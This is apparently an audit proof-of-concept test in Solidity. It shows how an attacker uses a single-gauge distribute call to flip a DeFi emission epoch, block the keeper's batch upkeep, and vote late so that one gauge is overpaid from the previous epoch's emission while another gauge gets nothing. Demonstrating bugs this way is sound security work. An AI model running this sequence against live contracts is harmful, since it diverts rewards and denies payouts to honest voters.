// SPDX-License-Identifier: MIT
pragma solidity 0.8.13;

import "./BaseC.sol";
import {EpochController} from "contracts/chainlink/EpochController.sol";

/// claim C-01: GaugeManager pays each gauge `weights(pool) at distribution time * index delta`,
/// but the index delta was sized with `totalWeight` at notify time. Votes cast after the epoch flip
/// (allowed 300 s into the epoch) on a gauge that is not yet distributed are paid out of the
/// previous epoch's emission. Anyone can trigger the flip with a one-gauge `distribute`, which also
/// makes `Minter.check()` false so the keeper's `performUpkeep` (distributeAll) reverts.
contract C01_LiveWeightEmission is BaseC {
    address internal carol = address(0xCA201);

    function test_C01_lateVoteStealsPreviousEpochEmission() public {
        _deployCore(3);
        EpochController ec = new EpochController();
        ec.initialize(address(minter), address(perm), address(gm));

        uint256 t0 = block.timestamp;                           // epoch E0 start
        uint256 aId = _lock(alice, 1_000e18, 4 * 365 days, false);
        uint256 bId = _lock(bob, 1_000e18, 4 * 365 days, false);
        uint256 cId = _lock(carol, 1_000e18, 4 * 365 days, false);
        uint256 xId = _lock(attacker, 500e18, 4 * 365 days, false); // attacker lock, never voted in E0

        vm.warp(t0 + NOVOTE + 1);
        _vote1(alice, aId, pools[0]);
        _vote1(bob, bId, pools[1]);
        _vote1(carol, cId, pools[2]);
        uint256 wB_E0 = voter.weights(pools[1]);
        uint256 total_E0 = voter.totalWeight();

        // ---- epoch E1 starts; attacker flips the epoch with a single-gauge distribute ----
        vm.warp(t0 + WEEK);
        address[] memory one = new address[](1);
        one[0] = gauges[0];
        vm.prank(attacker);
        gm.distribute(one);
        uint256 emission = MockGaugeC(gauges[0]).received() + black.balanceOf(address(gm));
        assertGt(emission, 0, "emission notified");

        // keeper can no longer run its batch for this epoch
        assertFalse(minter.check());
        vm.prank(admin);
        vm.expectRevert(bytes("condition not met"));
        ec.performUpkeep("");

        // ---- 301 s into E1 the attacker votes for pool B, then distributes B ----
        vm.warp(t0 + WEEK + NOVOTE + 1);
        _vote1(attacker, xId, pools[1]);
        one[0] = gauges[1];
        vm.prank(attacker);
        gm.distribute(one);

        uint256 fairB = emission * wB_E0 / total_E0;           // B's share of the E0 vote snapshot
        uint256 paidB = MockGaugeC(gauges[1]).received();
        emit log_named_uint("emission notified at flip", emission);
        emit log_named_uint("B fair share (E0 votes)  ", fairB);
        emit log_named_uint("B actually paid          ", paidB);
        assertGt(paidB, fairB + fairB / 3, "B over-paid out of E0 emission");

        // ---- gauge C, whose voters held weight for all of E0, can no longer be paid ----
        one[0] = gauges[2];
        vm.expectRevert();
        gm.distribute(one);
        assertEq(MockGaugeC(gauges[2]).received(), 0, "C got nothing");
        assertLt(black.balanceOf(address(gm)), gm.claimable(gauges[2]) + emission / 3, "GM short");
    }
}
